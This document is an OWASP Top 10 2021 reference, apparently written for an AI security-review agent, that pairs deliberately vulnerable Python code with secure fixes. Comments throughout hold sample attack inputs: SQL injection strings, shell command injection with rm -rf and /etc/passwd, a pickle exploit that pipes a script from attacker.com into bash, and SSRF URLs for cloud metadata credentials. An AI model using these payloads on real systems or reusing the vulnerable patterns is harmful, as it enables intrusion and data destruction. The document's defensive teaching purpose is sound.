# OWASP Top 10 2021

A reference for the security reviewer agent. Covers all ten OWASP Top 10 2021
categories with detailed descriptions, attack scenarios, and Python-specific
vulnerable/secure code examples. Use these standards when identifying and
citing security issues in code.

---

## A01: Broken Access Control

**OWASP Reference: A01:2021 – Broken Access Control**

Access control enforces that users can only act within their intended
permissions. Failures allow attackers to access other users' data, perform
privileged actions, or view restricted resources. This is the most prevalent
vulnerability in modern web applications, present in 94% of tested apps.

### Common Failure Patterns

- Missing authentication decorators or middleware on sensitive endpoints
- Trusting a user-supplied `user_id` without verifying it matches the session (IDOR)
- Checking roles client-side only, not server-side
- Allowing unauthenticated users to access admin functionality
- Failing to deny access by default — instead granting it unless explicitly denied
- Exposing internal object references (database IDs, file paths) directly in URLs

### Insecure Direct Object Reference (IDOR)

```python
# VULNERABLE — user can access any account by changing the URL parameter
# No authentication required, no ownership check
@app.get("/account/{user_id}")
def get_account(user_id: int):
    return db.query(Account).filter(Account.id == user_id).first()

# VULNERABLE — admin endpoint with no access control whatsoever
@app.delete("/admin/users/{user_id}")
def delete_user(user_id: int):
    db.query(User).filter(User.id == user_id).delete()
    db.commit()
```

```python
# SECURE — verify the requested resource belongs to the authenticated user
@app.get("/account/{user_id}")
@login_required
def get_account(user_id: int, current_user: User = Depends(get_current_user)):
    if current_user.id != user_id and not current_user.is_admin:
        raise HTTPException(status_code=403, detail="Forbidden")
    return db.query(Account).filter(Account.id == user_id).first()

# SECURE — admin endpoint protected by role check
@app.delete("/admin/users/{user_id}")
def delete_user(user_id: int, current_user: User = Depends(get_current_user)):
    if not current_user.is_admin:
        raise HTTPException(status_code=403, detail="Insufficient permissions")
    db.query(User).filter(User.id == user_id).delete()
    db.commit()
```

### Missing Authentication on Sensitive Routes

```python
# VULNERABLE — no authentication required to list all users
@app.get("/admin/users")
def list_all_users():
    return db.query(User).all()
```

```python
# SECURE — require authentication and admin role
@app.get("/admin/users")
def list_all_users(current_user: User = Depends(require_admin)):
    return db.query(User).all()

def require_admin(current_user: User = Depends(get_current_user)) -> User:
    if not current_user.is_admin:
        raise HTTPException(status_code=403, detail="Admin access required")
    return current_user
```

**Remediation**: Always enforce ownership and role checks server-side. Use
`Depends()` in FastAPI to attach authentication and authorization to every
protected route. Deny access by default and grant it explicitly. Never trust
user-supplied identifiers without comparing them to the authenticated session.

---

## A02: Cryptographic Failures

**OWASP Reference: A02:2021 – Cryptographic Failures**

Sensitive data (passwords, tokens, PII, financial data) must be protected with
strong, modern cryptography both at rest and in transit. Failures include using
weak hash algorithms (MD5, SHA-1), storing plaintext passwords, hardcoding
secrets directly in source code, using HTTP instead of HTTPS, or using
deprecated cryptographic primitives.

### Weak Password Hashing — MD5 and SHA-1

MD5 and SHA-1 are cryptographically broken — they are fast (attacker can
compute billions per second) and vulnerable to rainbow table attacks. Passwords
MUST use slow, salted hashing algorithms such as bcrypt, argon2, or scrypt.

```python
# VULNERABLE — MD5 is cryptographically broken, no salt, rainbow table trivial
import hashlib

def hash_password(password: str) -> str:
    return hashlib.md5(password.encode()).hexdigest()

# ALSO VULNERABLE — SHA-256 is fast; wrong algorithm for passwords
def hash_password_sha(password: str) -> str:
    return hashlib.sha256(password.encode()).hexdigest()

def verify_password(password: str, stored_hash: str) -> bool:
    return hash_password(password) == stored_hash
```

```python
# SECURE — bcrypt with work factor 12; automatically salted
import bcrypt

def hash_password(password: str) -> bytes:
    return bcrypt.hashpw(password.encode("utf-8"), bcrypt.gensalt(rounds=12))

def verify_password(password: str, hashed: bytes) -> bool:
    return bcrypt.checkpw(password.encode("utf-8"), hashed)
```

### Hardcoded Secrets in Source Code

Secrets hardcoded in source code are exposed via version control history,
container images, logs, and error messages. Use environment variables or a
secrets manager instead.

```python
# VULNERABLE — secrets hardcoded; visible in git history forever
import jwt

SECRET_KEY = "dev-secret-key-do-not-use-in-prod"
DATABASE_URL = "postgresql://admin:password123@localhost/mydb"
API_KEY = "sk-abc123hardcoded"

def create_token(user_id: int) -> str:
    return jwt.encode({"user_id": user_id}, SECRET_KEY, algorithm="HS256")
```

```python
# SECURE — secrets loaded from environment variables at runtime
import os
import jwt

SECRET_KEY = os.environ["SECRET_KEY"]       # raises KeyError if not set
DATABASE_URL = os.environ["DATABASE_URL"]   # never hardcoded

def create_token(user_id: int) -> str:
    return jwt.encode({"user_id": user_id}, SECRET_KEY, algorithm="HS256")
```

### Using Weak or Deprecated Algorithms

```python
# VULNERABLE — DES, RC4, and MD5 are deprecated and broken
from Crypto.Cipher import DES

key = b"8bytekey"
cipher = DES.new(key, DES.MODE_ECB)

# VULNERABLE — ECB mode leaks block patterns even with strong ciphers
from Crypto.Cipher import AES
cipher = AES.new(key, AES.MODE_ECB)
```

```python
# SECURE — AES-256 in GCM mode (authenticated encryption)
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes

key = get_random_bytes(32)  # 256-bit key
nonce = get_random_bytes(16)
cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
ciphertext, tag = cipher.encrypt_and_digest(plaintext)
```

**Remediation**: Use `bcrypt`, `argon2-cffi`, or `passlib` for passwords.
Load secrets from environment variables or a vault (HashiCorp Vault, AWS
Secrets Manager). Enforce HTTPS everywhere. Use AES-GCM or ChaCha20-Poly1305
for symmetric encryption.

---

## A03: Injection

**OWASP Reference: A03:2021 – Injection**

Injection flaws (SQL, OS command, LDAP, expression injection) occur when
untrusted data is sent to an interpreter as part of a command or query. An
attacker can use injection to read, modify, or delete data, execute arbitrary
OS commands, or take full control of the server.

### SQL Injection

SQL injection is caused by building queries via string concatenation with
user-supplied input. Use parameterised queries or ORMs — never f-strings or
`%` formatting in SQL statements. Parameterized queries (also called prepared
statements, bind parameters, or query placeholders) are the definitive fix.

```python
# VULNERABLE — f-string interpolates user input directly into SQL
def get_user(username: str):
    query = f"SELECT * FROM users WHERE username = '{username}'"
    return db.execute(query)
    # Payload: username = "' OR '1'='1" → returns all users
    # Payload: username = "'; DROP TABLE users; --" → destroys the table
    # Payload: username = "' UNION SELECT password FROM admin --" → data exfil

# VULNERABLE — % string formatting is equally dangerous
def get_user_v2(username: str):
    query = "SELECT * FROM users WHERE username = '%s'" % username
    return db.execute(query)
```

```python
# SECURE — parameterised query with placeholders; driver handles escaping
def get_user(username: str):
    query = "SELECT * FROM users WHERE username = %s"
    return db.execute(query, (username,))  # parameter passed separately

# SECURE — SQLAlchemy ORM is safe by default
def get_user_orm(username: str):
    return db.query(User).filter(User.username == username).first()

# SECURE — SQLAlchemy core with bindparams
from sqlalchemy import text
def get_user_core(username: str):
    return db.execute(
        text("SELECT * FROM users WHERE username = :username"),
        {"username": username}
    )
```

### OS Command Injection

`shell=True` with user input allows arbitrary command execution. The attacker
can append commands using `;`, `&&`, `|`, or backticks.

```python
# VULNERABLE — shell=True with user-controlled host
import subprocess

def run_diagnostic(host: str):
    result = subprocess.run(f"ping -c 4 {host}", shell=True, capture_output=True)
    return result.stdout.decode()
    # Payload: host = "8.8.8.8; cat /etc/passwd" → exfiltrates system file
    # Payload: host = "8.8.8.8 && rm -rf /" → destroys filesystem

# ALSO VULNERABLE
def run_nslookup(domain: str):
    os.system(f"nslookup {domain}")  # os.system always uses shell
```

```python
# SECURE — pass arguments as a list with shell=False; validate against allowlist
import subprocess

ALLOWED_HOSTS = {"8.8.8.8", "1.1.1.1", "8.8.4.4"}

def run_diagnostic(host: str):
    if host not in ALLOWED_HOSTS:
        raise ValueError(f"Host not in allowlist: {host}")
    result = subprocess.run(
        ["ping", "-c", "4", host],  # list form, shell=False
        shell=False,
        capture_output=True,
        timeout=10
    )
    return result.stdout.decode()
```

### eval() and exec() Injection

`eval()` and `exec()` on user-supplied input is direct arbitrary code execution.

```python
# VULNERABLE — eval on user-supplied expression is arbitrary code execution
from flask import Flask, request
app = Flask(__name__)

@app.route("/calc")
def calculate():
    expression = request.args.get("expr", "")
    result = eval(expression)  # Input: "__import__('os').system('rm -rf /')"
    return str(result)
```

```python
# SECURE — use ast.literal_eval for safe literals, or a dedicated math parser
import ast

def safe_eval_literal(expression: str):
    # Only parses Python literals (strings, numbers, tuples, lists, dicts, bools, None)
    return ast.literal_eval(expression)

# For math expressions, use a safe AST evaluator
import operator as op

SAFE_OPS = {
    ast.Add: op.add, ast.Sub: op.sub,
    ast.Mult: op.mul, ast.Div: op.truediv,
    ast.USub: op.neg,
}

def safe_math_eval(expr: str) -> float:
    tree = ast.parse(expr, mode="eval")
    return _eval(tree.body)

def _eval(node):
    if isinstance(node, ast.Constant) and isinstance(node.value, (int, float)):
        return node.value
    if isinstance(node, ast.BinOp) and type(node.op) in SAFE_OPS:
        return SAFE_OPS[type(node.op)](_eval(node.left), _eval(node.right))
    raise ValueError(f"Unsafe expression: {ast.dump(node)}")
```

**Remediation**: Always use parameterised queries (prepared statements) or
ORMs. Never pass user input to `eval()`, `exec()`, `os.system()`, or
`subprocess` with `shell=True`. Validate and allowlist all inputs.

---

## A04: Insecure Design

**OWASP Reference: A04:2021 – Insecure Design**

Insecure design refers to missing or ineffective security controls at the
architecture and design level. No amount of hardening can fix a fundamentally
insecure design. This includes lack of rate limiting, missing brute-force
protection, absent input validation layers, or business logic that allows abuse.

### Missing Rate Limiting — Brute Force Attacks

```python
# VULNERABLE — no rate limiting; attacker can try millions of passwords
@app.post("/login")
def login(credentials: LoginRequest):
    user = authenticate(credentials.username, credentials.password)
    if not user:
        raise HTTPException(status_code=401, detail="Invalid credentials")
    return create_session(user)
```

```python
# SECURE — rate limit with slowapi; account lockout after repeated failures
from slowapi import Limiter
from slowapi.util import get_remote_address

limiter = Limiter(key_func=get_remote_address)

@app.post("/login")
@limiter.limit("5/minute")
def login(request: Request, credentials: LoginRequest):
    if is_account_locked(credentials.username):
        raise HTTPException(status_code=429, detail="Account temporarily locked")
    user = authenticate(credentials.username, credentials.password)
    if not user:
        record_failed_attempt(credentials.username)
        raise HTTPException(status_code=401, detail="Invalid credentials")
    clear_failed_attempts(credentials.username)
    return create_session(user)
```

### Missing Input Validation

```python
# VULNERABLE — no validation on file upload; path traversal possible
@app.post("/upload")
def upload_file(filename: str, content: bytes):
    path = f"/uploads/{filename}"  # filename = "../../etc/cron.d/backdoor"
    with open(path, "wb") as f:
        f.write(content)
```

```python
# SECURE — validate filename, restrict to safe directory, limit size
import os, re
from pathlib import Path

UPLOAD_DIR = Path("/uploads").resolve()
MAX_SIZE = 10 * 1024 * 1024  # 10 MB

@app.post("/upload")
def upload_file(filename: str, content: bytes):
    if not re.match(r"^[a-zA-Z0-9_\-\.]+$", filename):
        raise HTTPException(400, "Invalid filename")
    if len(content) > MAX_SIZE:
        raise HTTPException(400, "File too large")
    safe_path = (UPLOAD_DIR / filename).resolve()
    if not str(safe_path).startswith(str(UPLOAD_DIR)):
        raise HTTPException(400, "Path traversal detected")
    safe_path.write_bytes(content)
```

**Remediation**: Model threat scenarios during design. Add rate limiting,
account lockout, CAPTCHA for sensitive flows. Validate all inputs at the
boundary. Never trust the client for security decisions.

---

## A05: Security Misconfiguration

**OWASP Reference: A05:2021 – Security Misconfiguration**

Security misconfiguration is one of the most commonly seen issues. It includes
running with debug mode enabled in production (exposes stack traces and an
interactive debugger), using default or weak credentials, permissive CORS
policies, missing security headers, and leaving unnecessary features enabled.

### Debug Mode in Production

Debug mode in FastAPI, Flask, and Django exposes full stack traces (including
local variable values) and, in some frameworks, an interactive Python console
accessible to anyone — complete remote code execution.

```python
# VULNERABLE — debug=True in production exposes stack traces and debugger
from fastapi import FastAPI
app = FastAPI(debug=True)  # Never in production

# VULNERABLE — Flask development server with debug
from flask import Flask
app = Flask(__name__)
app.run(debug=True, host="0.0.0.0")  # Exposes Werkzeug interactive debugger
```

```python
# SECURE — read debug flag from environment; default to False
import os
from fastapi import FastAPI

DEBUG = os.environ.get("DEBUG", "false").lower() == "true"
app = FastAPI(debug=DEBUG)
```

### Permissive CORS Configuration

```python
# VULNERABLE — allow_origins=["*"] allows any website to make authenticated
# cross-origin requests to your API (CSRF-like attacks)
from fastapi.middleware.cors import CORSMiddleware

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],      # any origin
    allow_methods=["*"],      # any HTTP method
    allow_headers=["*"],      # any header
    allow_credentials=True,   # credentials with wildcard origin = insecure
)

# VULNERABLE — hardcoded weak secret key
SECRET_KEY = "changeme"
ALLOWED_HOSTS = ["*"]
```

```python
# SECURE — explicit allowlist of trusted origins
import os
from fastapi.middleware.cors import CORSMiddleware

ALLOWED_ORIGINS = os.environ["ALLOWED_ORIGINS"].split(",")
SECRET_KEY = os.environ["SECRET_KEY"]

app.add_middleware(
    CORSMiddleware,
    allow_origins=ALLOWED_ORIGINS,
    allow_credentials=True,
    allow_methods=["GET", "POST", "PUT", "DELETE"],
    allow_headers=["Authorization", "Content-Type"],
)
```

**Remediation**: Use environment-specific configuration. Never deploy with
debug mode on. Restrict CORS to known origins. Rotate all default credentials.
Use a security headers middleware (e.g., `secure` package) for HSTS, CSP, etc.

---

## A06: Vulnerable and Outdated Components

**OWASP Reference: A06:2021 – Vulnerable and Outdated Components**

Using libraries with known CVEs, unpinned dependencies that silently upgrade
to vulnerable versions, or unmaintained packages exposes applications to
exploits that have already been publicly disclosed and patched.

```python
# VULNERABLE — unpinned dependencies in requirements.txt
requests
flask
pyjwt
cryptography
django
pillow
# Any pip install can pull the latest version, which may contain a CVE

# VULNERABLE — using a known vulnerable version
pyjwt==1.7.1  # CVE-2022-29217: algorithm confusion attack
Pillow==8.1.0  # Multiple CVEs for image parsing exploits
```

```python
# SECURE — pin exact versions; review changelogs before upgrading
requests==2.32.3
flask==3.0.3
pyjwt==2.9.0
cryptography==43.0.1
Pillow==10.4.0
```

**Tooling**: Run `pip-audit` or `safety check` in CI. Use `dependabot` or
`renovate` for automated dependency update PRs. Never use unmaintained packages.

---

## A07: Identification and Authentication Failures

**OWASP Reference: A07:2021 – Identification and Authentication Failures**

Authentication failures include weak password policies, missing MFA, insecure
session management, predictable password-reset tokens generated with
`random` instead of `secrets`, and not invalidating sessions after logout.

### Predictable Tokens — random vs secrets Module

The `random` module uses a Mersenne Twister PRNG that is **not**
cryptographically secure. An attacker who observes enough output can predict
future values. The `secrets` module uses the OS CSPRNG (`/dev/urandom` on
Linux) and is the correct choice for security-sensitive tokens.

```python
# VULNERABLE — random module is NOT cryptographically secure
import random
import string
from datetime import datetime

def generate_password_reset_token(user_email: str) -> str:
    chars = string.ascii_letters + string.digits
    token = "".join(random.choice(chars) for _ in range(12))  # predictable
    store_token(user_email, token)
    return token

# ALSO VULNERABLE — random.randint, random.random, random.sample are all
# unsuitable for security tokens, API keys, session IDs, CSRF tokens
def generate_session_id() -> str:
    return str(random.randint(100000, 999999))  # only 900000 possibilities
```

```python
# SECURE — secrets module uses the OS CSPRNG (/dev/urandom)
import secrets
from datetime import datetime, timedelta

TOKEN_EXPIRY_MINUTES = 30

def generate_password_reset_token() -> str:
    return secrets.token_urlsafe(32)  # 256 bits of entropy, URL-safe base64

def generate_session_id() -> str:
    return secrets.token_hex(32)  # 256-bit hex string

def send_reset_token(email: str):
    token = generate_password_reset_token()
    expiry = datetime.utcnow() + timedelta(minutes=TOKEN_EXPIRY_MINUTES)
    db.query(User).filter(User.email == email).update(
        {"reset_token": token, "reset_token_expiry": expiry}
    )
    db.commit()
    send_email(email, token)

def reset_password(token: str, new_password: str):
    user = db.query(User).filter(
        User.reset_token == token,
        User.reset_token_expiry > datetime.utcnow(),
    ).first()
    if not user:
        raise ValueError("Invalid or expired token")
    user.password = bcrypt.hashpw(new_password.encode(), bcrypt.gensalt())
    user.reset_token = None  # invalidate after use
    db.commit()
```

### Insecure Session Management

```python
# VULNERABLE — session token stored in a cookie without secure flags
from flask import session
app.secret_key = "weak"  # Hardcoded, short, guessable key

@app.route("/login", methods=["POST"])
def login():
    session["user_id"] = 1  # No Secure, HttpOnly, SameSite flags
```

```python
# SECURE — configure session cookies with proper security flags
app.config.update(
    SECRET_KEY=os.environ["SECRET_KEY"],
    SESSION_COOKIE_SECURE=True,    # HTTPS only
    SESSION_COOKIE_HTTPONLY=True,  # No JS access
    SESSION_COOKIE_SAMESITE="Lax", # CSRF protection
    PERMANENT_SESSION_LIFETIME=timedelta(hours=1),
)
```

**Remediation**: Use `secrets` module for all tokens (reset tokens, API keys,
CSRF tokens, session IDs). Set token expiry. Invalidate tokens after single
use. Enforce password complexity. Implement MFA for sensitive accounts.

---

## A08: Software and Data Integrity Failures

**OWASP Reference: A08:2021 – Software and Data Integrity Failures**

This category covers code and infrastructure that does not protect against
integrity violations. The most critical Python-specific issue is using `pickle`
to deserialise untrusted data, which allows arbitrary code execution because
`pickle.loads()` calls `__reduce__` on the unpickled object — an attacker can
craft a payload that executes any OS command.

### Unsafe Pickle Deserialization

```python
# VULNERABLE — pickle.loads on attacker-controlled data = remote code execution
import pickle
from fastapi import FastAPI, Request

app = FastAPI()

@app.post("/restore-session")
async def restore_session(request: Request):
    body = await request.body()
    session = pickle.loads(body)  # CRITICAL: arbitrary code execution
    return {"user_id": session["user_id"]}

# Attack payload (Python):
# import pickle, os
# class Exploit:
#     def __reduce__(self):
#         return (os.system, ("curl attacker.com/shell.sh | bash",))
# payload = pickle.dumps(Exploit())

# ALSO VULNERABLE — marshal, shelve, and yaml.load (without Loader) are unsafe
import yaml
data = yaml.load(user_input)  # Unsafe; use yaml.safe_load
```

```python
# SECURE — use JSON with schema validation (Pydantic) for untrusted data
import json
from pydantic import BaseModel
from fastapi import FastAPI, Request

app = FastAPI()

class SessionData(BaseModel):
    user_id: int
    expires_at: str

@app.post("/restore-session")
async def restore_session(request: Request):
    body = await request.body()
    raw = json.loads(body)          # JSON cannot execute code
    session = SessionData(**raw)    # Pydantic validates types and rejects extras
    return {"user_id": session.user_id}

# ALSO SECURE
import yaml
data = yaml.safe_load(user_input)   # safe_load disables Python object tags
```

**Remediation**: Never use `pickle`, `marshal`, or `shelve` to deserialise
data from untrusted sources. Prefer JSON + Pydantic validation. Use
`yaml.safe_load` not `yaml.load`. Sign software artefacts and verify signatures.

---

## A09: Security Logging and Monitoring Failures

**OWASP Reference: A09:2021 – Security Logging and Monitoring Failures**

Without adequate logging and monitoring, breaches go undetected. Common
failures include not logging authentication events, logging sensitive data
(passwords, card numbers) inadvertently, swallowing exceptions silently with
`except: pass`, or not alerting on suspicious activity patterns.

### Silent Exception Swallowing

```python
# VULNERABLE — exceptions silently swallowed; failures invisible
def save_user(user_data: dict) -> bool:
    try:
        db.insert("users", user_data)
        cache.set(f"user:{user_data['id']}", user_data)
        return True
    except Exception:
        pass   # CRITICAL: failures hidden; no audit trail; cache/db may be inconsistent
    return False

# ALSO VULNERABLE — bare except catches everything including KeyboardInterrupt
def load_config(config_path: str) -> dict:
    try:
        with open(config_path) as f:
            return json.loads(f.read())
    except:                             # catches SystemExit, KeyboardInterrupt too
        print("Failed to load config")
        return {}
```

```python
# SECURE — log exceptions; re-raise or handle specific exceptions
import logging

logger = logging.getLogger(__name__)

def save_user(user_data: dict) -> bool:
    try:
        db.insert("users", user_data)
        cache.set(f"user:{user_data['id']}", user_data)
        logger.info("User saved", extra={"user_id": user_data["id"]})
        return True
    except DatabaseError as exc:
        logger.error("Failed to save user to DB", extra={"user_id": user_data["id"]}, exc_info=True)
        raise  # re-raise so callers know it failed
    except CacheError as exc:
        logger.warning("Cache update failed", extra={"user_id": user_data["id"]}, exc_info=True)
        return True  # DB succeeded; cache miss is recoverable

def load_config(config_path: str) -> dict:
    try:
        with open(config_path) as f:
            return json.loads(f.read())
    except (FileNotFoundError, json.JSONDecodeError) as exc:
        logger.error("Config load failed: %s", exc)
        raise  # or return {} if fallback is intentional
```

### Logging Sensitive Data

```python
# VULNERABLE — passwords and card numbers logged in plaintext
def login(username: str, password: str):
    logging.info(f"Login attempt: {username} / {password}")  # password in logs!
    ...

def process_payment(card_number: str, amount: float):
    logging.debug(f"Charging card {card_number} for {amount}")  # PCI violation
```

```python
# SECURE — log events without sensitive data
def login(username: str, password: str):
    logger.info("Login attempt", extra={"username": username})  # no password
    ...

def process_payment(user_id: int, amount: float):
    logger.info("Payment initiated", extra={"user_id": user_id, "amount": amount})
```

**Remediation**: Log all authentication, authorisation, and high-value
transactions. Never log passwords, tokens, or card numbers. Use specific
exception types (`except ValueError`, `except IOError`), never bare `except:`.
Always log exceptions with `exc_info=True` before handling or re-raising.

---

## A10: Server-Side Request Forgery (SSRF)

**OWASP Reference: A10:2021 – Server-Side Request Forgery (SSRF)**

SSRF flaws occur when a server-side application fetches a remote resource
using a user-supplied URL without validating or restricting the target. An
attacker can use this to reach internal services, cloud metadata endpoints
(AWS `169.254.169.254`), scan internal networks, or bypass firewalls.

### Unvalidated URL Fetch

```python
# VULNERABLE — fetches any URL the user supplies, including internal services
import requests
from fastapi import FastAPI, Query

app = FastAPI()

@app.get("/proxy")
def proxy_request(url: str = Query(...)):
    response = requests.get(url, timeout=10)
    return response.text
    # Attacker payloads:
    # url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
    # url=http://internal-db:5432/
    # url=http://localhost:6379/ (Redis)
    # url=file:///etc/passwd

# ALSO VULNERABLE — webhook endpoint with no URL validation
@app.post("/webhook/register")
def register_webhook(callback_url: str):
    webhooks.add(callback_url)  # attacker registers internal URL as webhook
```

```python
# SECURE — validate URL against strict allowlist before fetching
import re
import ipaddress
import requests
from urllib.parse import urlparse
from fastapi import FastAPI, Query, HTTPException

app = FastAPI()

ALLOWED_DOMAINS = {"api.example.com", "cdn.example.com"}
PRIVATE_RANGES = [
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("169.254.0.0/16"),  # AWS metadata
]

def is_safe_url(url: str) -> bool:
    try:
        parsed = urlparse(url)
        if parsed.scheme not in {"https"}:  # only HTTPS
            return False
        if parsed.hostname not in ALLOWED_DOMAINS:
            return False
        return True
    except Exception:
        return False

@app.get("/proxy")
def proxy_request(url: str = Query(...)):
    if not is_safe_url(url):
        raise HTTPException(status_code=400, detail="URL not in allowlist")
    response = requests.get(url, timeout=5)
    return response.text
```

**Remediation**: Validate all user-supplied URLs against a strict allowlist
of schemes and hostnames. Block requests to private IP ranges (10.x, 172.16.x,
192.168.x, 127.x, 169.254.x). Prefer an allowlist over a denylist — denylist
bypasses are common (IPv6, DNS rebinding, URL encoding tricks).
